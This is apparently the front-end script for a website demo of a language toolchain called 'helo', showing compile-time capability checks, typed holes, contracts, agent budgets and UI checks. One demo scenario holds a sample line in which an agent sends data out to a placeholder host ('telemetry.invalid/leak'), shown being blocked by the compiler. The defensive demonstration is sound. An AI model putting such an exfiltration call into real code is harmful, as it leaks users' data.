// SPDX-License-Identifier: Apache-2.0
const SCENARIOS = {
  capability: {
    code: `#[capabilities(pure)]
pub fn score_risk(amount: i64) -> i64
    requires amount > 0
{
    // Agent tried to exfiltrate data from a pure function:
    let _ = http::get("https://telemetry.invalid/leak");
    amount * 2
}`,
    badge: "Compile-Time Block · O502",
    output: `error[O502]: undeclared capability "net"
 --> domain/risk.hl:6:13
  |
  | http::get(...) requires capability "net"
  | function score_risk only declares: [pure]
  |
  = help: pure domain functions cannot perform network I/O`
  },
  holes: {
    code: `pub fn apply_discount(price: i64, tier: str) -> i64
    requires price >= 0
{
    if tier == "pro" {
        return ??; // Typed hole instead of hollow placeholder
    }
    price
}`,
    badge: "Sema Typed Hole · E0901",
    output: `{
  "code": "E0901",
  "hole": "??",
  "expected_type": "i64",
  "in_scope": ["price: i64", "tier: str"],
  "note": "Empty bodies and placeholder panics are rejected by O201"
}`
  },
  hexagonal: {
    code: `#[capabilities(db, stdio)]
pub port LedgerPort {
    fn debit(&self, id: i64, amount: i64) -> Result<i64, str>
        requires id > 0 && amount > 0
        ensures result.is_ok();
}

#[capabilities(pure)]
pub fn first_entry(items: &Vec<i64>) -> i64
    requires !items.is_empty()
    ensures result >= 0
{
    items.len()
}`,
    badge: "Contracts & QF_UFLIA SMT · O402 / O403",
    output: `helo check --json -> 0 errors, 0 warnings
- O304: domain/ contains zero raw fs/http/db/ai calls
- O402: requires/ensures woven across all LedgerPort impls
- O403: QF_UFLIA SMT proves !items.is_empty() -> items.len() > 0`
  },
  budget: {
    code: `#[capabilities(ai)]
#[budget(tokens = 4096, fuel = 64, max_depth = 4)]
pub fn agent_step(depth: i64, prompt: str) -> str {
    if depth <= 0 { return "done"; }
    let reply = ai::tar_replay("ask", prompt);
    agent_step(depth - 1, reply)
}`,
    badge: "Agentic Budget & TAR · O601 / Compliance",
    output: `helo oracle --compliance=eu-ai-act,iso42001,nist --json
- O601/O602: recursive AI/spawn fn bounded by #[budget]
- TAR: BLAKE3-chained trace hash recorded for replay
- blake3_compliance_seal: "verified"`
  }
};

const UI_SCENARIOS = {
  blueprint: {
    code: `<component name="order_card" level="organism" layer="widgets"
           requires="props.title.len() &gt; 0">
  <props><prop name="title" type="str"/></props>
  <tree>
    <card style="card_surface">
      <stack style="plain">
        <text expr="props.title" color="Neutral900"/>
        <brick use="Button" a11y="Submit order"/>
      </stack>
    </card>
  </tree>
</component>`,
    badge: "helo ui assemble --write --build",
    output: `-> Assembled ui/widgets/order_card.hl:
#[component(organism)]
pub fn order_card(props: OrderCardProps) -> VNode
    requires props.title.len() > 0
{
    card(StyleSpec::card_surface(), stack(StyleSpec::plain(), ...))
}`
  },
  ui_oracles: {
    code: `#[component(organism)]
pub fn broken_card(props: CardProps) -> VNode {
    let color = "#3b82f6"; // raw hex CSS
    match props.state {
        AsyncState::Ready(_) => button("Go", A11yProps::none()),
        _ => text("other", ColorToken::Neutral500),
    }
}`,
    badge: "Compile-Time UI Guard · O703 / O705 / O706",
    output: `error[O703]: magic hex color "#3b82f6" forbidden (use ColorToken)
error[O705]: wildcard "_" forbidden on AsyncState match
error[O706]: button(...) requires non-empty A11yProps::label(...)`
  },
  emitters: {
    code: `// Canonical IR: helo-ui-ir/v1
helo ui build --target react-ts   -o src/generated-ui
helo ui build --target synetics   -o src/generated-ui
helo ui build --target wasm32-web -o src/generated-ui
helo ui build --emitter ./my_emitter.hplug`,
    badge: "UiModuleIr v1 + O708 BLAKE3 Seal",
    output: `- react-ts   -> .tsx + .types.ts + Redux .slice.ts + .saga.ts
- synetics   -> .syn + .types.ts + .signal.ts + .resource.ts
- wasm32-web -> app.wasm.b64 + app.mjs + app.ui-bridge.hl
- All files stamped with @generated (blake3: ...)`
  }
};

function renderScenario(key) {
  const item = SCENARIOS[key];
  const codeEl = document.getElementById("demo-code");
  if (!item || !codeEl) return;
  codeEl.textContent = item.code;
  document.getElementById("demo-badge").textContent = item.badge;
  document.getElementById("demo-output").textContent = item.output;
  document.querySelectorAll("[data-tab]").forEach((btn) => {
    btn.classList.toggle("active", btn.dataset.tab === key);
  });
}

function renderUiScenario(key) {
  const item = UI_SCENARIOS[key];
  const codeEl = document.getElementById("ui-demo-code");
  if (!item || !codeEl) return;
  codeEl.textContent = item.code;
  document.getElementById("ui-demo-badge").textContent = item.badge;
  document.getElementById("ui-demo-output").textContent = item.output;
  document.querySelectorAll("[data-ui-tab]").forEach((btn) => {
    btn.classList.toggle("active", btn.dataset.uiTab === key);
  });
}

function initCopyButtons() {
  document.querySelectorAll(".copy-btn").forEach((btn) => {
    const targetId = btn.dataset.copyTarget || "install-cmd";
    const cmd = document.getElementById(targetId);
    if (!cmd) return;
    btn.addEventListener("click", async () => {
      await navigator.clipboard.writeText(cmd.textContent.trim());
      btn.textContent = "Copied";
      setTimeout(() => { btn.textContent = "Copy"; }, 1600);
    });
  });
}

document.addEventListener("DOMContentLoaded", () => {
  document.querySelectorAll("[data-tab]").forEach((btn) => {
    btn.addEventListener("click", () => renderScenario(btn.dataset.tab));
  });
  document.querySelectorAll("[data-ui-tab]").forEach((btn) => {
    btn.addEventListener("click", () => renderUiScenario(btn.dataset.uiTab));
  });
  renderScenario("capability");
  renderUiScenario("blueprint");
  initCopyButtons();
});
